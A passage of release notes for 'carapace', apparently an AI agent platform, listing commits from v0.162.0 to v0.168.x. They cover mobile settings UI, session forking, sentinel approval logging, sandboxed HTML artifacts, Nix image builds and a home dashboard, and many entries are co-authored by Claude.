  Claude-Session: https://claude.ai/code/session_01Gv2aV1vgsw2Q7jz2bBtkKu

### 💄 UI/UX


- 💄 ui: make settings usable on phones
  ([`f200def`](https://github.com/thiesgerken/carapace/commit/f200defc50716d25a0fdba8de966e1a14747bc55))

  - Settings header: no duplicate title on mobile, tabs in one horizontally
    scrolling row that keeps the active tab in view (was three wrapped rows).
  - Jobs and Users: one scroll container on mobile instead of a list pane
    plus a squeezed nested editor pane; jobs list capped like users.
  - Sticky save bars on Account, Models and Jobs.
  - Tighter Jobs editor padding below sm.
  - Mobile drawer shows only the avatar, so the brand no longer collides
    with the header icons.
  - API keys description rendered its raw message key: next-intl parsed
    "<token>" as a rich-text tag.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1vgsw2Q7jz2bBtkKu

## v0.168.1 (2026-11-01)


### Other


- Merge pull request #426 from thiesgerken/feat/devshell-banner
  ([`6f0a0c4`](https://github.com/thiesgerken/carapace/commit/6f0a0c4936556f739ec7683a0d9399f2ad7beb67))

- Dev shell banner with the name in a gradient
  ([`5038bd6`](https://github.com/thiesgerken/carapace/commit/5038bd6ac0729d461e357118e55b7736776e5cab))

  The name stands out instead of "dev shell", and the commands sit on two lines with the versions and the docs link next to the name.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01EXNrax466QWCek61FCxHx9

### 💄 UI/UX


- 💄 style(devshell): banner with the name in a gradient
  ([`6f0a0c4`](https://github.com/thiesgerken/carapace/commit/6f0a0c4936556f739ec7683a0d9399f2ad7beb67))

## v0.168.0 (2026-10-31)


### ✨ Features


- ✨Merge pull request #425 from thiesgerken/feat/fork-origin
  ([`3e42563`](https://github.com/thiesgerken/carapace/commit/3e42563e7fcca30adfa004ca5d27d1735051d80d))

- ✨ feat(session): record a fork's origin and archive it
  ([`3e42563`](https://github.com/thiesgerken/carapace/commit/3e42563e7fcca30adfa004ca5d27d1735051d80d))

- ✨ feat(session): record a fork's origin and archive it
  ([`7206ac9`](https://github.com/thiesgerken/carapace/commit/7206ac9c31a50e2ab2d5d618d6d2142df88e079c))

  A forked session copies its source's events with their original timestamps, and its knowledge archive repeated them as if written there. The fork now records the source session id and how many leading events it inherited (trimmed when the fork is rewound into them), and the archive's session block carries it as `forked_from`, so indexers like ferret can skip the inherited turns.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz2fFPYsrVJoEw2gBE

### ♻️ Refactoring


- ♻️ refactor(session): rewind helpers take the active session
  ([`e9335af`](https://github.com/thiesgerken/carapace/commit/e9335af51bb62a2d171db1d381c0c679c1caed4e))

  Retry and reset already hold it, so the fork-origin trim and the request-state reset no longer depend on a lookup that could miss.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz2fFPYsrVJoEw2gBE

## v0.167.4 (2026-10-24)


### Other


- Merge pull request #421 from thiesgerken/fix/sentinel-approval-args
  ([`5e4b615`](https://github.com/thiesgerken/carapace/commit/5e4b615dea6ea2d7ec322948aba9e73c0ee7006f))

### 🐛 Bug Fixes


- 🐛 fix(security): show the sentinel which command the user approved
  ([`5e4b615`](https://github.com/thiesgerken/carapace/commit/5e4b615dea6ea2d7ec322948aba9e73c0ee7006f))

- 🐛 fix(security): show the sentinel which command the user approved
  ([`4e1b069`](https://github.com/thiesgerken/carapace/commit/4e1b069ed8c8195e4b58ee639a244cbf779fc300))

  The action log line for a user decision only said "[approval]: exec → approved", so the sentinel could not tell which command the user had approved or denied. Store the structured args on ApprovalEntry and render the line as "[user_decision]: user approved exec(command=...)".

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_014ieccikaFbCcPKRcGQwv3u

## v0.167.3 (2026-10-24)


### 🐛 Bug Fixes


- 🐛Merge pull request #420 from thiesgerken/fix/approved-commands-history
  ([`669e074`](https://github.com/thiesgerken/carapace/commit/669e0749b16a2f4b9f79168db4a869f906b25d7b))

- 🐛 fix(frontend): keep user-approved commands in reloaded history
  ([`669e074`](https://github.com/thiesgerken/carapace/commit/669e0749b16a2f4b9f79168db4a869f906b25d7b))

- 🐛 fix(frontend): keep user-approved commands in reloaded history
  ([`2e6331d`](https://github.com/thiesgerken/carapace/commit/2e6331d3e465886a728c0329a3fc42e6f1046af8))

  The server rewrites the escalated tool_call event in place once the user approves it, so the reloaded history has no escalated message left to patch. The projection then dropped the approved call together with its result. Only patch when an escalated message exists; otherwise render the event as the tool call.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_014ieccikaFbCcPKRcGQwv3u

## v0.167.2 (2026-10-23)


### 🐛 Bug Fixes


- 🐛⚡️Merge pull request #418 from thiesgerken/perf/shrink-images
  ([`3863409`](https://github.com/thiesgerken/carapace/commit/3863409ba6f04a202e4305317cf70d5c2a68d457))

- 🐛⚡️ perf: shrink Python and Bitwarden runtime images
  ([`3863409`](https://github.com/thiesgerken/carapace/commit/3863409ba6f04a202e4305317cf70d5c2a68d457))

- 🐛 fix: bind interpreter passthru to the stripped Python build
  ([`9b4f6b4`](https://github.com/thiesgerken/carapace/commit/9b4f6b417a8bf2894fd9fc1534cc22714e686f48))

### ♻️ Refactoring


- ♻️ refactor: simplify runtime image packaging after review
  ([`1e80505`](https://github.com/thiesgerken/carapace/commit/1e80505f805680eca43bc39d9a7fd6b673f340aa))

### ⚡ Performance


- ⚡️ perf: rebind Bitwarden helper scripts to slim Node
  ([`870b6bd`](https://github.com/thiesgerken/carapace/commit/870b6bd147a184966c74dbfbb2389c0c287035d1))

- ⚡️ perf: shrink Python and Bitwarden runtime images
  ([`8a0e101`](https://github.com/thiesgerken/carapace/commit/8a0e101f1c88e3197c60e566d529309cd1a035f9))

## v0.167.1 (2026-10-23)


### 🐛 Bug Fixes


- 🐛Merge pull request #417 from thiesgerken/ci/cachix
  ([`64818e0`](https://github.com/thiesgerken/carapace/commit/64818e0d70e4b76df3bc4db5b5716c4947efb0ae))

### ⚡ Performance


- ⚡ perf(ci): pull and push Nix builds through Cachix
  ([`64818e0`](https://github.com/thiesgerken/carapace/commit/64818e0d70e4b76df3bc4db5b5716c4947efb0ae))

- ⚡ perf(ci): pull and push Nix builds through Cachix
  ([`76d8245`](https://github.com/thiesgerken/carapace/commit/76d8245af611415a5713e34acc03870140a8480f))

  Replace the GitHub Actions store tarball with the thiesgerken Cachix cache. Every workflow reads it; only release runs push, through the daemon so intermediate builds are cached too. nix-fast-build skips outputs already in the cache. The flake offers the cache to local builds.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_011E7iMxc3j29x4jSHzXVjAB

## v0.167.0 (2026-10-23)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`afa1ddf`](https://github.com/thiesgerken/carapace/commit/afa1ddfa0ca1d0c2cf89dcb04a9fcb0564c412de))

## v0.166.0 (2026-10-23)


### Other


- Merge pull request #412 from thiesgerken/build/nix-images
  ([`90185a8`](https://github.com/thiesgerken/carapace/commit/90185a8f3baa14211fafea401bca4960e67a80aa))

- 🔀 merge: integrate the merged Python hook from main
  ([`1790ae7`](https://github.com/thiesgerken/carapace/commit/1790ae7a6c5e28a748ad5c7853e31539ffdf5dc3))

### ✨ Features


- ✨ feat: adopt Nix builds and hardened runtime images
  ([`90185a8`](https://github.com/thiesgerken/carapace/commit/90185a8f3baa14211fafea401bca4960e67a80aa))

## v0.165.1 (2026-10-23)


### Other


- Merge pull request #408 from thiesgerken/fix/python-pre-receive-hook
  ([`dd2c942`](https://github.com/thiesgerken/carapace/commit/dd2c9422742824241965266b6c850578a6b3bdc9))

- 🔀 merge: preserve artifact limits in the Python hook
  ([`d043893`](https://github.com/thiesgerken/carapace/commit/d043893c87891593e81df3848c9c622758b9e13b))

- ✅ test: reject oversized artifacts before sentinel evaluation
  ([`c1a5250`](https://github.com/thiesgerken/carapace/commit/c1a52503372095789ce4b30a469be371abb123ed))

- 🔀 merge: integrate origin/main and preserve artifact push limits
  ([`32b9f76`](https://github.com/thiesgerken/carapace/commit/32b9f7678510e0c92e6267e4469cdb4cf2e2f085))

### ♻️ Refactoring


- ♻️ Replace the sentinel pre-receive shell hook with Python
  ([`dd2c942`](https://github.com/thiesgerken/carapace/commit/dd2c9422742824241965266b6c850578a6b3bdc9))

### 💄 UI/UX


- 💄 style: remove redundant dev shell sync hint
  ([`55a86b0`](https://github.com/thiesgerken/carapace/commit/55a86b0ef778e3c353f19d4e0e03ffee1821e46a))

- 💄 style: brighten the dev shell welcome message
  ([`1d73fd6`](https://github.com/thiesgerken/carapace/commit/1d73fd6d5ad049fcf48a209b77657ddf6d6b1760))

## v0.165.0 (2026-10-23)


### Other


- Merge pull request #410 from thiesgerken/feat/artifacts
  ([`9fe2204`](https://github.com/thiesgerken/carapace/commit/9fe2204090bf32013a35e252a1736476836228ee))

- Merge pull request #416 from thiesgerken/feat/artifacts-session-link
  ([`f764bf7`](https://github.com/thiesgerken/carapace/commit/f764bf71c93656c0a050755e667e3eb34417db60))

- Merge pull request #415 from thiesgerken/feat/artifacts-badge-link
  ([`bf67f1c`](https://github.com/thiesgerken/carapace/commit/bf67f1c0f43af30c417075d9d87bf0804125559a))

- Merge pull request #414 from thiesgerken/feat/artifacts-card-row
  ([`1001ce4`](https://github.com/thiesgerken/carapace/commit/1001ce47fc2fa64ff241d84f3d04cb74f6214969))

- Merge pull request #413 from thiesgerken/feat/artifacts-card
  ([`7a7dc3d`](https://github.com/thiesgerken/carapace/commit/7a7dc3d85b33092670930262f20358cf425afc52))

- Merge pull request #411 from thiesgerken/feat/artifacts-viewer
  ([`64a538d`](https://github.com/thiesgerken/carapace/commit/64a538da884d0824109435c44447144f7b803cee))

- Merge pull request #407 from thiesgerken/feat/artifacts-skill
  ([`ba95ac8`](https://github.com/thiesgerken/carapace/commit/ba95ac8ed0589d1060ea3ec41036dae0263e7fd4))

- 📝 fix: tighten artifact authoring guidance and controls
  ([`1af5223`](https://github.com/thiesgerken/carapace/commit/1af5223951b98c2017e2309c1e4962baeb5feaaa))

- Merge pull request #405 from thiesgerken/feat/artifacts-share
  ([`ba18169`](https://github.com/thiesgerken/carapace/commit/ba18169bc668d7a24e594e894b961c8e1001eed3))

- 🔀 merge: integrate rendering updates into artifact sharing
  ([`0b859fb`](https://github.com/thiesgerken/carapace/commit/0b859fb4b8ab25697bedffd995f00158f69bb205))

- Merge pull request #404 from thiesgerken/feat/artifacts-render
  ([`65e2b39`](https://github.com/thiesgerken/carapace/commit/65e2b391f52a6323651ef6948d055d4770569001))

- 🔀 merge: integrate main into artifact rendering
  ([`7f7ccdf`](https://github.com/thiesgerken/carapace/commit/7f7ccdf9e70ab031b97fd917148d03b60336e9e9))

### ✨ Features


- ✨ feat: artifacts (sandboxed HTML pages, sharing, bundled skill)
  ([`9fe2204`](https://github.com/thiesgerken/carapace/commit/9fe2204090bf32013a35e252a1736476836228ee))

- ✨ feat: link artifacts to their originating sessions
  ([`f764bf7`](https://github.com/thiesgerken/carapace/commit/f764bf71c93656c0a050755e667e3eb34417db60))

- ✨ feat: link artifacts to their originating sessions
  ([`498231f`](https://github.com/thiesgerken/carapace/commit/498231ffa75571801e5ff4fb3e36db45680060c5))

- ✨ feat: streamline artifact card actions
  ([`1001ce4`](https://github.com/thiesgerken/carapace/commit/1001ce47fc2fa64ff241d84f3d04cb74f6214969))

- ✨ feat: streamline artifact card actions
  ([`ef4e340`](https://github.com/thiesgerken/carapace/commit/ef4e34088df80f3df1ee9afaf90593c4abb3368b))

- ✨ feat: identify artifact deliveries by snapshot title
  ([`7a7dc3d`](https://github.com/thiesgerken/carapace/commit/7a7dc3d85b33092670930262f20358cf425afc52))

- ✨ feat: identify artifact deliveries by snapshot title
  ([`652e249`](https://github.com/thiesgerken/carapace/commit/652e24912f67567475787b01a4b00bfdccfec9f2))

- ✨ feat: add a live artifact viewer and keep sent files visible
  ([`64a538d`](https://github.com/thiesgerken/carapace/commit/64a538da884d0824109435c44447144f7b803cee))

- ✨ feat: unify artifact browsing and authoring defaults
  ([`cc4d3ea`](https://github.com/thiesgerken/carapace/commit/cc4d3eadcded87ba46046fa32e920239135cb3f1))

- ✨ feat: add live artifact viewer and standalone file deliveries
  ([`d3b01ff`](https://github.com/thiesgerken/carapace/commit/d3b01ffe31169649ad56df930a3fa9dfc50763aa))

- ✨ feat: bundle artifact authoring skill
  ([`ba95ac8`](https://github.com/thiesgerken/carapace/commit/ba95ac8ed0589d1060ea3ec41036dae0263e7fd4))

- ✨ feat: bundle artifact authoring skill
  ([`08b74e3`](https://github.com/thiesgerken/carapace/commit/08b74e322e083ce6ba2f2bdd0b69ed55b1f72535))

- ✨ feat: add revocable public artifact sharing
  ([`ba18169`](https://github.com/thiesgerken/carapace/commit/ba18169bc668d7a24e594e894b961c8e1001eed3))

- ✨ feat: add revocable public artifact sharing
  ([`8570e2e`](https://github.com/thiesgerken/carapace/commit/8570e2e233f294dfc9a94cf00b855a82a2a055cc))

- ✨ feat: render sandboxed HTML artifacts in chat and knowledge
  ([`65e2b39`](https://github.com/thiesgerken/carapace/commit/65e2b391f52a6323651ef6948d055d4770569001))

- ✨ feat: render sandboxed HTML artifacts in chat and knowledge
  ([`2d89e03`](https://github.com/thiesgerken/carapace/commit/2d89e035477724c824bea18320cee4186228219d))

### 🐛 Bug Fixes


- 🐛 fix: place artifact shortcut beside its title
  ([`bf67f1c`](https://github.com/thiesgerken/carapace/commit/bf67f1c0f43af30c417075d9d87bf0804125559a))

- 🐛 fix: place artifact shortcut beside its title
  ([`b49c9f4`](https://github.com/thiesgerken/carapace/commit/b49c9f48238207ca055fcd1866a58bc364bae763))

- 🐛 fix: make artifacts self-contained and address review findings
  ([`98a8c5c`](https://github.com/thiesgerken/carapace/commit/98a8c5c9d47007b8b4602f0a45322ac0fab28e25))

### 🔒 Security


- 🔒 fix: restrict artifact sharing to browser sessions
  ([`decdbc7`](https://github.com/thiesgerken/carapace/commit/decdbc7f6a83fd02b7fe6b92e59da5ae4c9f3f6e))

## v0.164.0 (2026-10-22)


### Other


- Merge pull request #409 from thiesgerken/feat/organic-brand
  ([`9bacd5e`](https://github.com/thiesgerken/carapace/commit/9bacd5e0094733bea57cb0b7310792e96d140539))

- 🎨 fix: align turtle feet with wordmark baseline
  ([`4eef6cf`](https://github.com/thiesgerken/carapace/commit/4eef6cfb866fc6dc2451749bf19651c64d7e00a9))

### ✨ Features


- ✨ Adopt organic turtle and Fraunces branding
  ([`9bacd5e`](https://github.com/thiesgerken/carapace/commit/9bacd5e0094733bea57cb0b7310792e96d140539))

- ✨ feat: adopt organic turtle and Fraunces branding
  ([`c12404c`](https://github.com/thiesgerken/carapace/commit/c12404c6816665bc91075338c18731711a127345))

- ✨ force release
  ([`fce176d`](https://github.com/thiesgerken/carapace/commit/fce176dc4598824960d309dae31f1ffba32afc3e))

### 🐛 Bug Fixes


- 🐛 fix: tighten image isolation and verification
  ([`68f985e`](https://github.com/thiesgerken/carapace/commit/68f985e7af5fa786e11e782e3ea621e47da6cbe7))

- 🐛 fix: provide trust roots to hermetic Python checks
  ([`2911787`](https://github.com/thiesgerken/carapace/commit/2911787ee7717e5a37e03993d86be6ccc8aee316))

### 🔧 Configuration


- 🔧 build: lock pnpm package manager metadata
  ([`6145109`](https://github.com/thiesgerken/carapace/commit/614510967f756fd624db16451417a92f7136c8c4))

- 🔧 build: add Nix runtime images and offline build inputs
  ([`80c190d`](https://github.com/thiesgerken/carapace/commit/80c190dd2f5e12a80609504b329ca81412ca2208))

- 🔧 build: bundle licensed variable fonts for offline frontend builds
  ([`416cfb0`](https://github.com/thiesgerken/carapace/commit/416cfb0515150af6d2be139758ee92226957e786))

- 🔧 fix: restrict Ruff package discovery to src
  ([`ab68eba`](https://github.com/thiesgerken/carapace/commit/ab68eba45657ab55afd3d9c766d2b1dd04f27120))

### ⚡ Performance


- ⚡️ perf: isolate Python package build inputs
  ([`9aa8a78`](https://github.com/thiesgerken/carapace/commit/9aa8a78c636566d5cd50a052bbd11ecd934d659c))

### 👷 CI/Build


- 👷 ci: separate Nix verification from trusted image publishing
  ([`7d9f3a8`](https://github.com/thiesgerken/carapace/commit/7d9f3a8b1c578fcd25aa0270fc1cb818ac3cb55a))

### 🔒 Security


- 🔒 fix: harden application pods for non-root images
  ([`81f6d46`](https://github.com/thiesgerken/carapace/commit/81f6d46ad683bd7fb4789664d963c17b3bf3d3c8))

### ♻️ Refactoring


- ♻️ refactor: extract and simplify the Python pre-receive hook
  ([`13cd5fd`](https://github.com/thiesgerken/carapace/commit/13cd5fd1b6af24fd5cb55ad65196aaaacf3f3090))

- ♻️ refactor: run the sentinel pre-receive hook with Python
  ([`3d0e182`](https://github.com/thiesgerken/carapace/commit/3d0e182bd70959515fd04d9259bc83424a6ecbbc))

## v0.163.2 (2026-10-22)


### Other


- Merge pull request #403 from thiesgerken/fix/sent-file-inline-html
  ([`735dfb9`](https://github.com/thiesgerken/carapace/commit/735dfb9e9525a887b5f1802b4560af43e7688b64))

### 🔒 Security


- 🔒 fix: restrict sent-file inline responses to raster images
  ([`735dfb9`](https://github.com/thiesgerken/carapace/commit/735dfb9e9525a887b5f1802b4560af43e7688b64))

- 🔒 fix: restrict sent-file inline responses to raster images
  ([`b44665b`](https://github.com/thiesgerken/carapace/commit/b44665b54e82b07b96602e6dadcb2649b0c0bee9))

## v0.163.1 (2026-10-18)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.14.0
  ([`2fdd7d7`](https://github.com/thiesgerken/carapace/commit/2fdd7d72c8e4004f155ccdbdd67fd847f06155d2))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.163.0 (2026-10-18)


### ✨ Features


- ✨Merge pull request #398 from thiesgerken/feat/ferret-skill
  ([`5cdd9ca`](https://github.com/thiesgerken/carapace/commit/5cdd9ca1c49cf8b54504351ba987a1924885a2a9))

- ✨ Bundle opt-in Ferret discovery and honor disabled skills
  ([`5cdd9ca`](https://github.com/thiesgerken/carapace/commit/5cdd9ca1c49cf8b54504351ba987a1924885a2a9))

- ✨ feat(skills): bundle opt-in Ferret discovery and honor disabled skills
  ([`e6fc2ef`](https://github.com/thiesgerken/carapace/commit/e6fc2ef5386d5a77c3d4ddfd5f46adbf6cb95dca))

### Other


- 📝 docs(skills): separate operator setup and make Web opt-in
  ([`27ecccd`](https://github.com/thiesgerken/carapace/commit/27ecccddc20fdeb7818ca2d14f5c495beceec567))

## v0.162.4 (2026-10-17)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.13.0
  ([`d395bfc`](https://github.com/thiesgerken/carapace/commit/d395bfc571824aa0e39e3ca3e12afd2c6c496aa7))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.162.3 (2026-10-16)


### Other


- Merge pull request #395 from thiesgerken/renovate/all-routine-dependencies
  ([`0b476df`](https://github.com/thiesgerken/carapace/commit/0b476dff0dcfd8803bf9ecbfd3b9bedc10085912))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`0b476df`](https://github.com/thiesgerken/carapace/commit/0b476dff0dcfd8803bf9ecbfd3b9bedc10085912))

- ⬆️ chore: upgrade all routine dependency updates
  ([`d671d8a`](https://github.com/thiesgerken/carapace/commit/d671d8a21df7b301bac46319237028624880ff61))

## v0.162.2 (2026-10-13)


### Other


- Merge pull request #394 from thiesgerken/fix/prose-list-markers
  ([`16f4bef`](https://github.com/thiesgerken/carapace/commit/16f4befe81ba8b55eaa9ba3d1db8b43705b81ea0))

### 🐛 Bug Fixes


- 🐛 fix: render bullets and numbers in markdown lists
  ([`16f4bef`](https://github.com/thiesgerken/carapace/commit/16f4befe81ba8b55eaa9ba3d1db8b43705b81ea0))

- 🐛 fix: render bullets and numbers in markdown lists
  ([`34e0d90`](https://github.com/thiesgerken/carapace/commit/34e0d90cbe76487232a3e45732146afbc3dc9ed2))

  Tailwind preflight resets list-style to none and the custom .prose rules only set padding, so lists rendered as bare indented text.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01JasFnKGyCz2br8gfGnvWba

## v0.162.1 (2026-10-13)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.11.2
  ([`093b415`](https://github.com/thiesgerken/carapace/commit/093b4151387eaedc3049ea3ff8da6efe57881443))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.162.0 (2026-10-11)


### ✨ Features


- ✨Merge pull request #384 from thiesgerken/feat/home-dashboard
  ([`525e4f9`](https://github.com/thiesgerken/carapace/commit/525e4f95a2299d0ddeeaba0d3062e89b187082e6))

- ✨ feat: home page with composer, open loops and this week
  ([`525e4f9`](https://github.com/thiesgerken/carapace/commit/525e4f95a2299d0ddeeaba0d3062e89b187082e6))

- ✨ feat: dismiss open loops on the home page, with undo
  ([`d6f6c8b`](https://github.com/thiesgerken/carapace/commit/d6f6c8b357b2eac7ea0a94715be4dfe425cdfe0f))

- ✨ feat: dismiss open loops on the home page, with undo
  ([`eb6d90f`](https://github.com/thiesgerken/carapace/commit/eb6d90f8e781e1f37b74a3948cd2ef4f25fb7ad7))

  Each open loop gets a Done (✓) button next to Continue, shown on hover or focus with a pointer and always on touch screens. Dismissing hides the loop at once and leaves an inline Undo for six seconds while the dismiss request runs; a failed request brings the loop back with the error. Focus moves to Undo, back to the restored loop's button, and to the block when the undo row expires. Built against the open-loop id and POST/DELETE /api/home/open-loops/{id}/dismiss contract.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat: dismiss open loops on the home page
  ([`bf2461a`](https://github.com/thiesgerken/carapace/commit/bf2461af4d6f2a0abf813c9cf0ad4538a044d2cc))

- ✨ feat: dismiss open loops on the home page
  ([`fe8eaff`](https://github.com/thiesgerken/carapace/commit/fe8eaffd05bb9499cd36f78d1ff1eb5e08fb30f3))

  Open loops get a stable id (session id plus normalized text), and the user can dismiss and restore them. Dismissals survive re-extraction while the wording stays the same and go away with the session or its purged extractions.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: home page with composer, open loops and this week
  ([`1ad01e1`](https://github.com/thiesgerken/carapace/commit/1ad01e11fbcae8a6fde1a030f0f02d035c3b11e7))

- ✨ feat: GET /api/home with open loops, the week so far and notices
  ([`234d2bf`](https://github.com/thiesgerken/carapace/commit/234d2bf15c94246df9e4a9f15c2d9f3a3e089b52))

- ✨ feat: GET /api/home with open loops, the week so far and notices
  ([`7054f10`](https://github.com/thiesgerken/carapace/commit/7054f10e5fd398fcac32796912a04b36a3075d15))

  The home page needs the last week's open loops with a link back into each session, a short picture of the current week, and notices that only show up when something needs attention. Everything comes from existing memory records and the engine's active sessions; privacy and ownership are checked on the session row at read time.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat: home page with a composer, open loops and this week
  ([`aa47f67`](https://github.com/thiesgerken/carapace/commit/aa47f67adc8e736689ad07187d06f7d1ede1f24d))

  The empty home screen becomes a place to pick things up: a composer that starts a session with the typed message (the session-options ▾ next to it), notice chips for pending approvals, failed and outdated memory and a memory budget near its limit, the open loops of the last week with a link back into each session, and this week's digest or session abstracts. Without memory it is the composer and one line.

  The message reaches the new session through ChatView's initialMessage, sent once the socket is connected and history loaded. The Tasks tab accepts ?status= so the failed-tasks chip can land on a filtered list. Built against the GET /api/home contract from #384, on mocks.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

### Other


- Merge pull request #392 from thiesgerken/home/loop-checkbox
  ([`c5b678d`](https://github.com/thiesgerken/carapace/commit/c5b678d7909f720622ddea670a3cbdee8251c0c7))

- Merge pull request #391 from thiesgerken/home/dismiss-upsert
  ([`34c0213`](https://github.com/thiesgerken/carapace/commit/34c0213f7781568986d67d7a4fa37308bb8b1746))

- Merge branch 'feat/home-dashboard' into home/dismiss-upsert
  ([`822c742`](https://github.com/thiesgerken/carapace/commit/822c742ae3a0cc8fff6f12d365e6d23c1c0d5419))

- Merge pull request #390 from thiesgerken/home/dismiss-open-loops
  ([`d6f6c8b`](https://github.com/thiesgerken/carapace/commit/d6f6c8b357b2eac7ea0a94715be4dfe425cdfe0f))

- Merge branch 'feat/home-dashboard' into home/dismiss-open-loops
  ([`46a965c`](https://github.com/thiesgerken/carapace/commit/46a965c6bbd47af67e9ec58c751a3188dc7b9150))

- Merge pull request #389 from thiesgerken/home/dismiss-loops
  ([`bf2461a`](https://github.com/thiesgerken/carapace/commit/bf2461af4d6f2a0abf813c9cf0ad4538a044d2cc))

- Merge pull request #388 from thiesgerken/home/composer-bottom
  ([`e7c389d`](https://github.com/thiesgerken/carapace/commit/e7c389dcee68c49ce857e5fc223983edf631318a))

- Merge pull request #387 from thiesgerken/home/dashboard-ui
  ([`1ad01e1`](https://github.com/thiesgerken/carapace/commit/1ad01e11fbcae8a6fde1a030f0f02d035c3b11e7))

- Merge branch 'feat/home-dashboard' into home/dashboard-ui
  ([`c6e5f88`](https://github.com/thiesgerken/carapace/commit/c6e5f88e77dfe33a4025942b672d2de58396211d))

- Merge pull request #386 from thiesgerken/home/this-week-flip
  ([`6f33d22`](https://github.com/thiesgerken/carapace/commit/6f33d220be0744ee91f7d285c3819cbed2de9061))

- Merge pull request #385 from thiesgerken/home/api
  ([`234d2bf`](https://github.com/thiesgerken/carapace/commit/234d2bf15c94246df9e4a9f15c2d9f3a3e089b52))

- 📝 docs: describe the home page's this-week order after #386
  ([`c1d95f1`](https://github.com/thiesgerken/carapace/commit/c1d95f100b9ff669da9be350aa19f7d9fc977d3c))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🎉 init: integration branch for the home dashboard
  ([`d9f2622`](https://github.com/thiesgerken/carapace/commit/d9f262210f2a9fb21c8f29bb106b132a249c9d54))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01NkHyCyWAAKp79dDUaVrZmY

### 💄 UI/UX


- 💄 style: dismiss open loops with a to-do circle on the left
  ([`c5b678d`](https://github.com/thiesgerken/carapace/commit/c5b678d7909f720622ddea670a3cbdee8251c0c7))

- 💄 style: give the open-loop circle a 44px tap target
  ([`a36de5b`](https://github.com/thiesgerken/carapace/commit/a36de5bd41986198d74a9ddb2efbf84915e174c5))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 style: dismiss open loops with a to-do circle on the left
  ([`dc12450`](https://github.com/thiesgerken/carapace/commit/dc12450628dcec4334fddba62b70f9e6db5654be))

  The bare ✓ after "Continue →" read oddly. Each loop now starts with a round to-do circle: hollow while open, previewing a check on hover and focus, filled in the undo row. Continue stands alone on the right. Undo, per-loop request ordering and focus handling are unchanged.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 style: pin the home composer where a session's composer sits
  ([`e7c389d`](https://github.com/thiesgerken/carapace/commit/e7c389dcee68c49ce857e5fc223983edf631318a))

- 💄 style: pin the home composer where a session's composer sits
  ([`0cf7542`](https://github.com/thiesgerken/carapace/commit/0cf7542a6639d24143569572b443158e5aac74ef))

  The home page now uses the chat view's frame: the composer at the foot of the main column, in the same place and width as in a session, with open loops above it in the same column width and This week in the inspector's column on desktop (below the loops on mobile). The session options ▾ moved into the input row and opens upward. The composer's textarea is padded to the height of its buttons, so a single line sits centred instead of low; this also fixes the chat composer.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

### 🐛 Bug Fixes


- 🐛 fix: dismiss open loops with an upsert instead of check-then-insert
  ([`34c0213`](https://github.com/thiesgerken/carapace/commit/34c0213f7781568986d67d7a4fa37308bb8b1746))

- 🐛 fix: send an open loop's undo only after its dismissal
  ([`4c55384`](https://github.com/thiesgerken/carapace/commit/4c5538496b20b775f09a53ee275d30ba800609c5))

  Dismiss and undo fired independent requests, so a quick Undo could reach the server first: the DELETE was a no-op, the late POST dismissed the loop, and the page showed a loop the server had hidden. Each loop's requests now chain on the previous one.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix: treat dismissing an aged-out open loop as done
  ([`b7ec13a`](https://github.com/thiesgerken/carapace/commit/b7ec13a0e53cdac6ad5922cdd8e05f47c8771b05))

  The backend answers 404 when the loop is no longer among the user's current ones; restoring it with an error would show a loop that is not open anymore.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix: dismiss open loops with an upsert instead of check-then-insert
  ([`fd94e84`](https://github.com/thiesgerken/carapace/commit/fd94e84406956bdd3e52f44683598f2da4a55cd9))

